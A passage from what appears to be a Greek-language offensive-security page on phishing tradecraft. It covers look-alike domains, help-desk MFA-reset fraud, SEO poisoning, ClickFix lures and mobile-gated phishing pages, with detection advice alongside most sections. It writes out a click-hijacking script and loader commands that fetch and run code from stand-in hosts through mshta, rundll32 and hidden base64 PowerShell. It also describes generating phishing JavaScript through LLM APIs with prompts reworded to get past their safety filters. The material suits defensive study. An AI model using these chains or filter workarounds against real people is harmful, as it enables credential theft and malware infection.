Ωστόσο, υπάρχουν και άλλοι τρόποι για να μάθετε αν το θύμα **αναζητά ενεργά ύποπτες δραστηριότητες ηλεκτρονικού ψαρέματος στο διαδίκτυο** , όπως εξηγείται στο:


{{#ref}}
detecting-phising.md
{{#endref}}

Μπορείτε να **αγοράσετε έναν τομέα με πολύ παρόμοιο όνομα** με τον τομέα του θύματος **ή/και να δημιουργήσετε ένα πιστοποιητικό** για έναν **υποτομέα** ενός τομέα που ελέγχετε εσείς, **ο οποίος να περιέχει** τη **λέξη-κλειδί** του τομέα του θύματος. Αν το **θύμα** πραγματοποιήσει οποιουδήποτε είδους **αλληλεπίδραση DNS ή HTTP** με αυτούς, θα γνωρίζετε ότι **αναζητά ενεργά** ύποπτους τομείς και θα πρέπει να είστε πολύ διακριτικοί.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Αξιολόγηση της απόπειρας ηλεκτρονικού ψαρέματος

Χρησιμοποιήστε το [**Phishious** ](https://github.com/Rices/Phishious)για να αξιολογήσετε αν το email σας θα καταλήξει στον φάκελο ανεπιθύμητης αλληλογραφίας ή αν θα αποκλειστεί ή θα πετύχει τον σκοπό του.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Παραβίαση ταυτότητας με προσωπική εξυπηρέτηση (επαναφορά MFA από το Help Desk)

Οι σύγχρονες ομάδες εισβολής παρακάμπτουν όλο και συχνότερα τα δολώματα μέσω email και **στοχεύουν απευθείας τη ροή εργασιών του γραφείου υποστήριξης / ανάκτησης ταυτότητας** για να παρακάμψουν το MFA.  Η επίθεση βασίζεται εξ ολοκλήρου στη χρήση των διαθέσιμων εργαλείων: μόλις ο χειριστής αποκτήσει έγκυρα διαπιστευτήρια, μετακινείται πλευρικά χρησιμοποιώντας ενσωματωμένα εργαλεία διαχείρισης — δεν απαιτείται κακόβουλο λογισμικό.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Ροή επίθεσης
1. Αναγνώριση του θύματος 
   * Συγκεντρώστε προσωπικά και εταιρικά στοιχεία από το LinkedIn, παραβιάσεις δεδομένων, δημόσια αποθετήρια GitHub κ.λπ.  
   * Εντοπίστε ταυτότητες υψηλής αξίας (στελέχη, IT, οικονομικό τμήμα) και εξακριβώστε την **ακριβή διαδικασία του γραφείου υποστήριξης** για την επαναφορά κωδικού πρόσβασης / MFA.
2. Κοινωνική μηχανική σε πραγματικό χρόνο  
   * Καλέστε τηλεφωνικά, μέσω Teams ή συνομιλίας το γραφείο υποστήριξης, προσποιούμενοι τον στόχο (συχνά με **πλαστογραφημένη αναγνώριση καλούντος** ή **κλωνοποιημένη φωνή**).  
   * Παρουσιάστε τα προσωπικά δεδομένα (PII) που συλλέξατε προηγουμένως, για να περάσετε την επαλήθευση βάσει γνώσεων.  
   * Πείστε τον υπάλληλο να **επαναφέρει το μυστικό MFA** ή να πραγματοποιήσει **ανταλλαγή SIM** σε έναν καταχωρισμένο αριθμό κινητού.
3. Άμεσες ενέργειες μετά την απόκτηση πρόσβασης (≤60 λεπτά σε πραγματικές περιπτώσεις)  
   * Εξασφαλίστε αρχική πρόσβαση μέσω οποιασδήποτε διαδικτυακής πύλης SSO.  
   * Καταγράψτε τα στοιχεία του AD / AzureAD χρησιμοποιώντας ενσωματωμένα εργαλεία (χωρίς απόθεση εκτελέσιμων αρχείων):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Πλευρική μετακίνηση μέσω **WMI**, **PsExec** ή νόμιμων παραγόντων **RMM** που είναι ήδη στη λίστα επιτρεπόμενων στο περιβάλλον.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Εντοπισμός και μετριασμός κινδύνου
* Αντιμετωπίστε την ανάκτηση ταυτότητας από το γραφείο υποστήριξης ως **προνομιακή ενέργεια** – απαιτήστε πρόσθετη επαλήθευση ταυτότητας και έγκριση προϊσταμένου.
* Εφαρμόστε κανόνες **Εντοπισμού και Αντιμετώπισης Απειλών Ταυτότητας (ITDR)** / **UEBA** που ειδοποιούν για:  
  * Αλλαγή μεθόδου MFA + έλεγχος ταυτότητας από νέα συσκευή / γεωγραφική τοποθεσία.  
  * Άμεση αναβάθμιση δικαιωμάτων του ίδιου υποκειμένου (χρήστης-→-διαχειριστής).  
* Καταγράφετε τις κλήσεις στο γραφείο υποστήριξης και απαιτείτε **επιστροφή κλήσης σε ήδη καταχωρισμένο αριθμό** πριν από οποιαδήποτε επαναφορά.
* Εφαρμόστε **πρόσβαση Just-In-Time (JIT) / προνομιακή πρόσβαση** , ώστε οι λογαριασμοί μετά την επαναφορά να **μην** αποκτούν αυτόματα διακριτικά υψηλών προνομίων.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Εξαπάτηση μεγάλης κλίμακας – δηλητηρίαση SEO και καμπάνιες «ClickFix»
Οι ομάδες κυβερνοεγκλήματος αντισταθμίζουν το κόστος των στοχευμένων επιχειρήσεων με μαζικές επιθέσεις που μετατρέπουν τις **μηχανές αναζήτησης και τα διαφημιστικά δίκτυα σε κανάλια διανομής**.<sup>[[6]](#references)</sup>

1. Η **δηλητηρίαση SEO / η κακόβουλη διαφήμιση** προωθεί ένα πλαστό αποτέλεσμα, όπως το `chromium-update[.]site`, στην κορυφή των διαφημιζόμενων αποτελεσμάτων αναζήτησης.
2. Το θύμα κατεβάζει ένα μικρό **πρόγραμμα φόρτωσης πρώτου σταδίου** (συχνά JS/HTA/ISO). Παραδείγματα που εντόπισε η Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Το πρόγραμμα φόρτωσης εξάγει cookies του προγράμματος περιήγησης και βάσεις δεδομένων διαπιστευτηρίων και κατόπιν κατεβάζει ένα **αθόρυβο πρόγραμμα φόρτωσης** , το οποίο αποφασίζει – *σε πραγματικό χρόνο* – αν θα αναπτύξει:
   * RAT (π.χ. AsyncRAT, RustDesk)
   * λογισμικό ransomware / wiper
   * στοιχείο μονιμότητας (κλειδί Run του μητρώου + προγραμματισμένη εργασία)

### <span class="translation-source-anchor" id="hardening-tips"></span>Συμβουλές ενίσχυσης της ασφάλειας
* Αποκλείστε τα πρόσφατα καταχωρισμένα domain και εφαρμόστε **προηγμένο φιλτράρισμα DNS / URL** τόσο στις *διαφημίσεις αναζήτησης* όσο και στο ηλεκτρονικό ταχυδρομείο.
* Περιορίστε την εγκατάσταση λογισμικού σε υπογεγραμμένα πακέτα MSI / Store και απαγορεύστε μέσω πολιτικής την εκτέλεση `HTA`, `ISO`, `VBS`.
* Παρακολουθείτε για θυγατρικές διεργασίες προγραμμάτων περιήγησης που ανοίγουν προγράμματα εγκατάστασης:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Αναζητήστε LOLBins που καταχρώνται συχνά τα προγράμματα φόρτωσης πρώτου σταδίου (π.χ. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Υφαρπαγή κλικ στο κουμπί λήψης με δρομολόγηση μέσω TDS
Ορισμένες πλαστές πύλες λογισμικού διατηρούν το ορατό `href` λήψης να οδηγεί στη **γνήσια** διεύθυνση GitHub/έκδοσης, αλλά υποκλέπτουν την **πρώτη** αλληλεπίδραση του χρήστη μέσω JavaScript και οδηγούν το θύμα σε μια αλυσίδα **Συστήματος Κατανομής Κυκλοφορίας (TDS)** αντί γι’ αυτήν.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Βασικά χαρακτηριστικά:
- Το hook εκτελείται συνήθως στη **φάση καταγραφής** (`true`) στο `document`, επομένως ενεργοποιείται πριν από τους χειριστές συμβάντων του ιστότοπου.
- Το Chrome χρησιμοποιεί συχνά το `mousedown` αντί για το `click`, ώστε η ανακατεύθυνση να συνδέεται με μια έγκυρη **χειρονομία χρήστη** και να αυξάνεται η πιθανότητα παράκαμψης του αποκλεισμού αναδυόμενων παραθύρων.
- Ορισμένες παραλλαγές ανοίγουν εκ των προτέρων το `about:blank` ή δημιουργούν τεχνητά κλικ `<a target="_blank">` και ορίζουν τη διεύθυνση URL του TDS μόνο αργότερα.
- Τα όρια από την πλευρά του προγράμματος περιήγησης αποθηκεύονται συχνά στο `localStorage`, οπότε το **πρώτο κλικ** μπορεί να οδηγήσει στο κακόβουλο λογισμικό, ενώ οι ανανεώσεις/επαναλήψεις επιστρέφουν στον φαινομενικά αβλαβή ορατό σύνδεσμο.
- Το TDS μπορεί να εφαρμόζει περιορισμούς βάσει παραπέμποντος, domain εισόδου, γεωγραφικής θέσης, αποτυπώματος προγράμματος περιήγησης/συσκευής, ελέγχων VPN/κέντρων δεδομένων, πλαισίου κλικ και μετρητών ανά συνεδρία, καθιστώντας τις επαναλήψεις των αναλυτών μη ντετερμινιστικές.

Ιδέες για τους αμυνόμενους:
- Συγκρίνετε το **εμφανιζόμενο** `href` με τον **πραγματικό** προορισμό πλοήγησης που δημιουργείται τη στιγμή του κλικ.
- Αναζητήστε χειριστές `document.addEventListener(..., true)` που καλούν τόσο το `preventDefault()` όσο και το `stopImmediatePropagation()` γύρω από τα `window.open`, `about:blank` ή τεχνητά κλικ σε συνδέσμους.
- Αντιμετωπίστε τις συστάδες νεοεγγεγραμμένων domain λήψης λογισμικού που φορτώνουν όλα το ίδιο στάδιο CloudFront/JS ως μοτίβο δηλητηρίασης SEO/TDS υψηλής ένδειξης.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix από ψεύτικες σελίδες επαλήθευσης + λήψεις LOLBAS που μοιάζουν με αρχεία αρχειοθέτησης
Ορισμένοι κλάδοι TDS καταλήγουν σε μια ψεύτικη σελίδα επαλήθευσης (τύπου Cloudflare/IUAM), η οποία υποδεικνύει στο θύμα να εκτελέσει ένα έμπιστο δυαδικό αρχείο των Windows, όπως το:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- Το `mshta.exe` εκτελεί το **HTA/VBScript στην αρχή της απόκρισης**, ακόμη κι αν η διεύθυνση URL προσποιείται ότι δείχνει σε αρχείο αρχειοθέτησης `.7z`· τα δεδομένα αρχειοθέτησης που έχουν προστεθεί μπορεί να είναι καθαρά παραπλανητικά.
- Τα επόμενα στάδια συχνά συνεχίζουν να παραποιούν τον τύπο αρχείου (`.rtf` για PowerShell, `.asar` για Python, ZIP με δυαδικά αρχεία που έχουν συμπληρωθεί με επιπλέον δεδομένα) και έπειτα μεταβαίνουν σε **χειροκίνητη αντιστοίχιση PE / εκτέλεση στη μνήμη**.
- Αν αντιμετωπίζετε μία από αυτές τις αλυσίδες, διατηρήστε **τα δεδομένα δικτύου και μνήμης από την πρώτη επιτυχημένη εκτέλεση**: οι επόμενες επαναλήψεις μπορεί να εμφανίζουν μόνο μια αβλαβή διαδρομή προγράμματος εγκατάστασης/SFX ή να αποτυγχάνουν, επειδή η αποδέσμευση του payload/κλειδιού συνδέθηκε με την αρχική συνεδρία TDS.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Τεχνικές παράδοσης DLL μέσω ClickFix (ψεύτικη ενημέρωση CERT)
* Δόλωμα: κλωνοποιημένη εθνική ανακοίνωση CERT με κουμπί **Ενημέρωση** που εμφανίζει οδηγίες «επιδιόρθωσης» βήμα προς βήμα. Ζητείται από τα θύματα να εκτελέσουν ένα αρχείο batch που κατεβάζει ένα DLL και το εκτελεί μέσω του `rundll32`.<sup>[[12]](#references)</sup>
* Συνήθης αλυσίδα batch που παρατηρήθηκε:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * Το `Invoke-WebRequest` αποθηκεύει το payload στο `%TEMP%`, μια σύντομη αναμονή αποκρύπτει τις διακυμάνσεις της δικτυακής καθυστέρησης και έπειτα το `rundll32` καλεί το εξαγόμενο σημείο εισόδου (`notepad`).
* Το DLL στέλνει στοιχεία ταυτότητας του κεντρικού υπολογιστή και επικοινωνεί με το C2 κάθε λίγα λεπτά. Οι απομακρυσμένες εντολές αποστέλλονται ως **PowerShell κωδικοποιημένο σε base64** , εκτελούνται κρυφά και με παράκαμψη της πολιτικής:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Αυτό διατηρεί την ευελιξία του C2 (ο διακομιστής μπορεί να αλλάζει εργασίες χωρίς να ενημερώνει το DLL) και αποκρύπτει τα παράθυρα κονσόλας. Αναζητήστε διεργασίες PowerShell-απογόνους του `rundll32.exe` που χρησιμοποιούν μαζί τα `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Οι αμυνόμενοι μπορούν να αναζητήσουν κλήσεις επιστροφής HTTP(S) της μορφής `...page.php?tynor=<COMPUTER>sss<USER>` και διαστήματα polling 5 λεπτών μετά τη φόρτωση του DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Κακόβουλη διαφήμιση μέσω RTB που ενεργοποιείται με την εμφάνιση

Σε αντίθεση με ένα χορηγούμενο αποτέλεσμα αναζήτησης που απαιτεί κλικ, μια διαφήμιση RTB μπορεί να φορτώσει JavaScript τρίτου μέρους όταν το δημιουργικό της εμφανίζεται σε ιστότοπο ή εφαρμογή. Το Citizen Lab παρατήρησε διαφημιστικές ετικέτες που καλούσαν ξεχωριστό διακομιστή λήψης αποφάσεων με αναγνωριστικά διαφήμισης. Οι περισσότερες εμφανίσεις έλαβαν κενή απόκριση· επιλεγμένες εμφανίσεις μπορούσαν να λάβουν JavaScript. Επομένως, μια αβλαβής απόκριση κατά την επανάληψη δεν αποδεικνύει ότι όλοι οι θεατές έλαβαν το ίδιο περιεχόμενο.<sup>[[14]](#references)</sup>

Πρόκειται για **μηχανισμό παράδοσης**, όχι για εκμετάλλευση ευπάθειας από μόνο του: η εκτέλεση JavaScript σε περιβάλλον απόδοσης διαφημίσεων δεν εγκαθιστά αυτόματα λογισμικό υποκλοπής. Δεν αποκαλύφθηκε η υποκείμενη εκμετάλλευση ευπάθειας του προγράμματος περιήγησης ή του λειτουργικού συστήματος, επομένως μια εμφάνιση διαφήμισης ή ένα αίτημα προς διακομιστή λήψης αποφάσεων από μόνα τους δεν αποτελούν απόδειξη μόλυνσης. Για την πλευρά της σύνδεσης αναγνωριστικών στη στόχευση RTB, δείτε το [Μοντελοποίηση απειλών και διαχωρισμός ταυτότητας](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Επιχειρήσεις ηλεκτρονικού «ψαρέματος» με ενισχυμένη χρήση τεχνητής νοημοσύνης
Οι εισβολείς συνδυάζουν πλέον **API LLM και κλωνοποίησης φωνής** για πλήρως εξατομικευμένα δολώματα και αλληλεπίδραση σε πραγματικό χρόνο.

| Επίπεδο | Παράδειγμα χρήσης από παράγοντα απειλής |
|-------|-----------------------------|
|Αυτοματοποίηση|Δημιουργία και αποστολή >100 χιλιάδων email / SMS με τυχαιοποιημένη διατύπωση και συνδέσμους παρακολούθησης.|
|Παραγωγική τεχνητή νοημοσύνη|Παραγωγή *μοναδικών* email που αναφέρονται σε δημόσιες συγχωνεύσεις και εξαγορές, σε εσωτερικά αστεία από τα μέσα κοινωνικής δικτύωσης· φωνή deepfake διευθύνοντος συμβούλου σε απάτη μέσω τηλεφωνικής επιστροφής κλήσης.|
|Πρακτορική τεχνητή νοημοσύνη|Αυτόνομη καταχώριση τομέων, συλλογή πληροφοριών ανοικτού κώδικα και σύνταξη μηνυμάτων ηλεκτρονικού ταχυδρομείου επόμενου σταδίου όταν ένα θύμα κάνει κλικ αλλά δεν υποβάλλει διαπιστευτήρια.|

**Άμυνα:**  
• Προσθέστε **δυναμικά πανό** που επισημαίνουν μηνύματα τα οποία αποστέλλονται από μη αξιόπιστους αυτοματισμούς (μέσω ανωμαλιών ARC/DKIM).  
• Εφαρμόστε **φράσεις πρόκλησης για βιομετρική επαλήθευση φωνής** για τηλεφωνικά αιτήματα υψηλού κινδύνου.  
• Προσομοιώνετε συνεχώς δολώματα που δημιουργούνται από τεχνητή νοημοσύνη στα προγράμματα ευαισθητοποίησης – τα στατικά πρότυπα είναι ξεπερασμένα.

Δείτε επίσης – κατάχρηση πρακτορικής περιήγησης για υποκλοπή διαπιστευτηρίων μέσω ηλεκτρονικού «ψαρέματος»:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Δείτε επίσης – κατάχρηση τοπικών εργαλείων CLI και MCP από πράκτορες τεχνητής νοημοσύνης (για απογραφή και ανίχνευση μυστικών):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Συναρμολόγηση JavaScript ηλεκτρονικού «ψαρέματος» κατά τον χρόνο εκτέλεσης με τη βοήθεια LLM (δημιουργία κώδικα στο πρόγραμμα περιήγησης)

Οι εισβολείς μπορούν να διανείμουν HTML που φαίνεται αβλαβές και να **δημιουργούν το πρόγραμμα υποκλοπής κατά τον χρόνο εκτέλεσης** ζητώντας JavaScript από ένα **αξιόπιστο API LLM** και έπειτα εκτελώντας το στο πρόγραμμα περιήγησης (π.χ. `eval` ή δυναμικό `<script>`).<sup>[[8]](#references)</sup>

1. **Η προτροπή ως τεχνική συσκότισης:** κωδικοποιούν στο prompt διευθύνσεις URL εξαγωγής δεδομένων/συμβολοσειρές Base64· επαναδιατυπώνουν το κείμενο για να παρακάμπτουν τα φίλτρα ασφαλείας και να περιορίζουν τις παραισθήσεις.
2. **Κλήση API από την πλευρά του πελάτη:** κατά τη φόρτωση, η JS καλεί ένα δημόσιο LLM (Gemini/DeepSeek/κ.λπ.) ή έναν διακομιστή μεσολάβησης CDN· στο στατικό HTML υπάρχει μόνο η προτροπή/κλήση API.
3. **Συναρμολόγηση και εκτέλεση:** συνενώνουν την απόκριση και την εκτελούν (πολυμορφική ανά επίσκεψη):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phish/exfil:** ο παραγόμενος κώδικας εξατομικεύει το δόλωμα (π.χ. ανάλυση token του LogoKit) και στέλνει τα διαπιστευτήρια στο endpoint που αποκρύπτεται στην προτροπή.

**Χαρακτηριστικά αποφυγής εντοπισμού**
- Η κίνηση κατευθύνεται σε γνωστούς τομείς LLM ή σε αξιόπιστους διακομιστές μεσολάβησης CDN· μερικές φορές μέσω WebSockets προς ένα backend.
- Δεν υπάρχει στατικό payload· το κακόβουλο JS υπάρχει μόνο μετά την απόδοση.
- Οι μη ντετερμινιστικές παραγωγές δημιουργούν **μοναδικά** προγράμματα υποκλοπής ανά συνεδρία.

**Ιδέες για εντοπισμό**
- Εκτελείτε αναλύσεις σε sandbox με ενεργοποιημένο το JS· επισημαίνετε το **`eval` κατά την εκτέλεση/τη δυναμική δημιουργία script που προέρχεται από απαντήσεις LLM**.
- Αναζητήστε POST από το frontend προς API LLM, τα οποία ακολουθούνται αμέσως από `eval`/`Function` στο κείμενο που επιστρέφεται.
- Ενεργοποιήστε ειδοποίηση για μη εγκεκριμένους τομείς LLM στην κίνηση του client και για επακόλουθα POST διαπιστευτηρίων.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Κόπωση MFA / παραλλαγή βομβαρδισμού με ειδοποιήσεις push – αναγκαστική επαναφορά
Πέρα από τον κλασικό βομβαρδισμό με ειδοποιήσεις push, οι χειριστές απλώς **επιβάλλουν νέα εγγραφή MFA** κατά τη διάρκεια της κλήσης στο γραφείο υποστήριξης, ακυρώνοντας το υπάρχον token του χρήστη. Κάθε επόμενη προτροπή σύνδεσης φαίνεται νόμιμη στο θύμα.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Παρακολουθείτε συμβάντα AzureAD/AWS/Okta όπου τα **`deleteMFA` + `addMFA`** συμβαίνουν **μέσα σε λίγα λεπτά από την ίδια IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Παραβίαση προχείρου / Pastejacking

Οι εισβολείς μπορούν να αντιγράψουν κρυφά κακόβουλες εντολές στο πρόχειρο του θύματος από μια παραβιασμένη ή πλαστογραφημένη με typosquatting ιστοσελίδα και στη συνέχεια να το εξαπατήσουν ώστε να τις επικολλήσει στο **Win + R**, στο **Win + X** ή σε ένα παράθυρο τερματικού, εκτελώντας αυθαίρετο κώδικα χωρίς λήψη ή συνημμένο.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Ηλεκτρονικό ψάρεμα σε κινητά και διανομή κακόβουλων εφαρμογών (Android και iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Παραβίαση σύνδεσης συσκευής WhatsApp μέσω κοινωνικής μηχανικής με QR
* Μια σελίδα-δόλωμα (π.χ. ψεύτικο «κανάλι» υπουργείου/CERT) εμφανίζει έναν κωδικό QR WhatsApp Web/Desktop και ζητά από το θύμα να τον σαρώσει, προσθέτοντας κρυφά τον εισβολέα ως **συνδεδεμένη συσκευή**.<sup>[[12]](#references)</sup>
* Ο εισβολέας αποκτά αμέσως πρόσβαση σε συνομιλίες/επαφές μέχρι να καταργηθεί η συνεδρία. Τα θύματα μπορεί αργότερα να δουν μια ειδοποίηση «συνδέθηκε νέα συσκευή»· οι αμυνόμενοι μπορούν να αναζητήσουν απρόσμενα συμβάντα σύνδεσης συσκευής λίγο μετά από επισκέψεις σε μη έμπιστες σελίδες QR.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Ηλεκτρονικό ψάρεμα με περιορισμό σε κινητές συσκευές για αποφυγή crawlers/sandbox
Οι χειριστές περιορίζουν όλο και συχνότερα τις ροές ηλεκτρονικού ψαρέματος μέσω ενός απλού ελέγχου συσκευής, ώστε οι crawlers για υπολογιστές να μην φτάνουν στις τελικές σελίδες. Ένα συνηθισμένο μοτίβο είναι ένα μικρό script που ελέγχει αν το DOM υποστηρίζει αφή και στέλνει το αποτέλεσμα σε ένα endpoint διακομιστή· οι μη κινητοί clients λαμβάνουν HTTP 500 (ή κενή σελίδα), ενώ στους χρήστες κινητών εμφανίζεται η πλήρης ροή.<sup>[[7]](#references)</sup>

Ελάχιστο απόσπασμα client (τυπική λογική):

```html
<script src="/static/detect_device.js"></script>
```

Λογική `detect_device.js` (απλοποιημένη):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Συχνά παρατηρούμενη συμπεριφορά διακομιστή:
- Ορίζει ένα cookie συνεδρίας κατά την πρώτη φόρτωση.
- Δέχεται `POST /detect {"is_mobile":true|false}`.
- Επιστρέφει 500 (ή placeholder) σε επόμενα GET όταν `is_mobile=false`· προβάλλει περιεχόμενο ηλεκτρονικού ψαρέματος μόνο αν ισχύει `true`.

Μέθοδοι διερεύνησης και ευρετικές ανίχνευσης:
- Ερώτημα urlscan: `filename:"detect_device.js" AND page.status:500`
- Τηλεμετρία ιστού: ακολουθία `GET /static/detect_device.js` → `POST /detect` → HTTP 500 για μη κινητές συσκευές· οι νόμιμες διαδρομές θυμάτων από κινητές συσκευές επιστρέφουν 200, μαζί με επακόλουθο HTML/JS.
- Αποκλείστε ή ελέγξτε σχολαστικά σελίδες που προβάλλουν περιεχόμενο αποκλειστικά βάσει του `ontouchstart` ή παρόμοιων ελέγχων συσκευής.

Συμβουλές άμυνας:
- Εκτελείτε προγράμματα ανίχνευσης με αποτυπώματα παρόμοια με κινητών συσκευών και ενεργοποιημένη JavaScript, ώστε να αποκαλύπτεται το περιεχόμενο που είναι κρυμμένο πίσω από ελέγχους.
- Ειδοποιείτε για ύποπτες αποκρίσεις 500 μετά από `POST /detect` σε πρόσφατα καταχωρισμένους τομείς.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Έλεγχοι κάμερας με έγκριση από διακομιστή σε ψεύτικες συνεντεύξεις

Μια ψεύτικη πύλη συνέντευξης μπορεί να παρουσιάσει μια βλάβη της κάμερας ως λόγο εγκατάστασης ενός υποτιθέμενου προγράμματος οδήγησης. Σε μία πύλη, το κουμπί «Έναρξη» διάβαζε το `driverStatus` του λογαριασμού, που παρεχόταν από τον διακομιστή, **πριν** καλέσει το `navigator.mediaDevices.getUserMedia()`. Όταν η κατάσταση ήταν μηδενική, παρέλειπε το αίτημα πρόσβασης στην κάμερα, εμφάνιζε μια κατάσταση ελέγχου για έξι δευτερόλεπτα και έπειτα εμφάνιζε ένα σφάλμα συμβατότητας. Το πραγματικό αίτημα πρόσβασης στην κάμερα γινόταν μόνο για λογαριασμούς που είχαν επισημανθεί ως έχοντες εγκαταστήσει το πρόγραμμα οδήγησης. Το βίντεο ήταν προαιρετικό, επομένως η αποτυχία ήταν δόλωμα και όχι τεχνική προϋπόθεση.<sup>[[15]](#references)</sup>

Το σφάλμα παρέπεμπε τους υποψηφίους σε μια σελίδα «προτεινόμενης διαμόρφωσης VS Code». Αυτή η σελίδα επέλεγε μια λήψη ειδικά για την πλατφόρμα, χρησιμοποιώντας το user agent του προγράμματος περιήγησης, και έδινε στον υποψήφιο οδηγίες να την εκτελέσει τοπικά· το πρόγραμμα εγκατάστασης που λάμβανε κατέβαζε και εκτελούσε έναν φορτωτή Node. Το άνοιγμα μόνο της σελίδας της κάμερας δεν την εκτελούσε. Η ίδια διαδικασία πρόσληψης προσέφερε επίσης ένα έργο για το σπίτι με ξεχωριστό [μηχανισμό ενεργοποίησης πρόσθετου Tailwind κατά τον χρόνο δημιουργίας](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Δημιουργία παραλλαγών τομέων που χρησιμοποιούνται σε επιθέσεις ηλεκτρονικού ψαρέματος (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Εντοπισμός επιθέσεων ηλεκτρονικού ψαρέματος: εργαλεία και τεχνικές (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Υποκλοπή διαπιστευτηρίων και παράκαμψη του 2FA με το noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Κλοπή συνεδριών και παράκαμψη του 2FA με το EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Πώς να εγκαταστήσετε και να ρυθμίσετε το DKIM με το Postfix στο Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Παγκόσμια έκθεση αντιμετώπισης περιστατικών Unit 42 2025 – έκδοση κοινωνικής μηχανικής](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Αθόρυβο smishing – υποδομές ηλεκτρονικού ψαρέματος με στόχευση κινητών και ευρετικές ανίχνευσης (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Το επόμενο μέτωπο επιθέσεων συναρμολόγησης κατά τον χρόνο εκτέλεσης: αξιοποίηση LLM για τη δημιουργία JavaScript ηλεκτρονικού ψαρέματος σε πραγματικό χρόνο](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Πλαστοπροσωπία, παραβίαση κλικ και TDS: στο εσωτερικό ενός οικοσυστήματος διανομής κακόβουλου λογισμικού](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting στο Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Παραβίαση της κίνησης προς το windows.com της Microsoft με αλλοίωση bit (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
